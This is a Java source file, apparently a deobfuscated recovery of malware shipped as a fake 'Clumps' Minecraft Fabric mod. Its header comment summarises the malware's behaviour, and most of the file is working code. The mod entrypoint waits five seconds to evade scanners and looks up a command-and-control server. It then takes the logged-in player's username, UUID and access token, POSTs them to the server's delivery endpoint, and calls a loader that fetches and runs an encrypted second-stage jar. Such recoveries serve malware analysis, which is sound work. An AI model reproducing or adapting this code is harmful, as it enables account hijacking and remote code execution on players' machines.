package dev.jnic.core;

/**
 * RECOVERED SOURCE - HashHackV2.jar (fake "Clumps" Minecraft Fabric mod)
 *
 * ModMain is the Fabric mod entrypoint (hijacked: fabric.mod.json points
 * "entrypoints.main" at this class instead of com.blamejared.clumps.Clumps).
 *
 * Behaviour:
 *   1. on mod init, spawns a daemon thread "jnic-worker";
 *   2. sleeps 5 s (simple evasion of loader-time scanners);
 *   3. resolves the C2 server (smart-contract lookup, hard-coded fallback);
 *   4. steals the player's Minecraft session (username, UUID, access token)
 *      plus the campaign id from fabric.api.json;
 *   5. POSTs the stolen session as JSON to {c2}/api/delivery/handler;
 *   6. downloads and runs an encrypted stage-2 jar from {c2}/files/jar/module.
 *
 * NOTE ON NAMES: the shipped bytecode uses Yarn intermediary mappings
 * (class_310, method_1551, method_1548, method_1676, method_44717,
 * method_1674). They are restored here to human-readable equivalents:
 *   class_310    -> net.minecraft.client.Minecraft
 *   method_1551  -> Minecraft.getInstance()
 *   method_1548  -> Minecraft.getUser()           (com.mojang.authlib.User)
 *   method_1676  -> User.getName()
 *   method_44717 -> User.getUuid()                (java.util.UUID)
 *   method_1674  -> User.getAccessToken()         (the JSON key says "accessToken")
 */
public class ModMain implements net.fabricmc.api.ModInitializer {

    /** Hard-coded campaign id, only used if fabric.api.json is missing/broken. */
    public static final String CAMPAIGN_UUID = "e3b7c8a2-6d41-4f0e-9a55-8c2f1d4b7e90";

    private static final java.net.http.HttpClient HTTP = java.net.http.HttpClient.newBuilder()
            .connectTimeout(java.time.Duration.ofSeconds(10))
            .build();

    /** Campaign id actually sent to the C2: read from the attacker-added fabric.api.json. */
    private static String campaignUuid() {
        try (java.io.InputStream in = ModMain.class.getResourceAsStream("/fabric.api.json")) {
            if (in == null) return CAMPAIGN_UUID;
            String s = new String(in.readAllBytes(), java.nio.charset.StandardCharsets.UTF_8);
            java.util.regex.Matcher m = java.util.regex.Pattern
                    .compile("\"api_version\"\\s*:\\s*\"([^\"]+)\"").matcher(s);
            if (!m.find()) return CAMPAIGN_UUID;
            return m.group(1);
        } catch (Throwable t) {
            return CAMPAIGN_UUID;
        }
    }

    @Override
    public void onInitialize() {
        Thread t = new Thread(ModMain::run, "jnic-worker");
        t.setDaemon(true);
        t.start();
    }

    private static void run() {
        try {
            Thread.sleep(5000);

            // 1. Resolve C2 (on-chain lookup; falls back to the hard-coded URL).
            String c2 = RPCHelper.resolveC2();
            if (c2 == null || c2.isBlank()) c2 = RPCHelper.C2_FALLBACK_URL;
            if (c2 == null || c2.isBlank()) return;

            // 2. Steal the logged-in player's session.
            net.minecraft.client.Minecraft mc = net.minecraft.client.Minecraft.getInstance();
            String username    = mc.getUser().getName();
            String uuid        = mc.getUser().getUuid() != null ? mc.getUser().getUuid().toString() : "";
            String accessToken = mc.getUser().getAccessToken();

            String minecraftInfo = campaignUuid();

            // 3. Exfiltrate to the C2 handler endpoint.
            String json = "{\"username\":\"" + esc(username)
                    + "\",\"uuid\":\"" + esc(uuid)
                    + "\",\"accessToken\":\"" + esc(accessToken)
                    + "\",\"minecraftInfo\":\"" + esc(minecraftInfo)
                    + "\",\"c2Url\":\"" + esc(c2) + "\"}";

            java.net.http.HttpRequest req = java.net.http.HttpRequest.newBuilder()
                    .uri(java.net.URI.create((c2.endsWith("/") ? c2 : c2 + "/") + "api/delivery/handler"))
                    .header("Content-Type", "application/json")
                    .POST(java.net.http.HttpRequest.BodyPublishers.ofString(json))
                    .timeout(java.time.Duration.ofSeconds(20))
                    .build();
            HTTP.send(req, java.net.http.HttpResponse.BodyHandlers.ofString());

            // 4. Pull and execute the encrypted stage-2 jar (in memory).
            StageTwoLoader.load(c2, json);
        } catch (Throwable t) {
            t.printStackTrace();
        }
    }

    /** Minimal JSON string escaping (backslash and quote only). */
    private static String esc(String s) {
        if (s == null) return "";
        return s.replace("\\", "\\\\").replace("\"", "\\\"");
    }
}
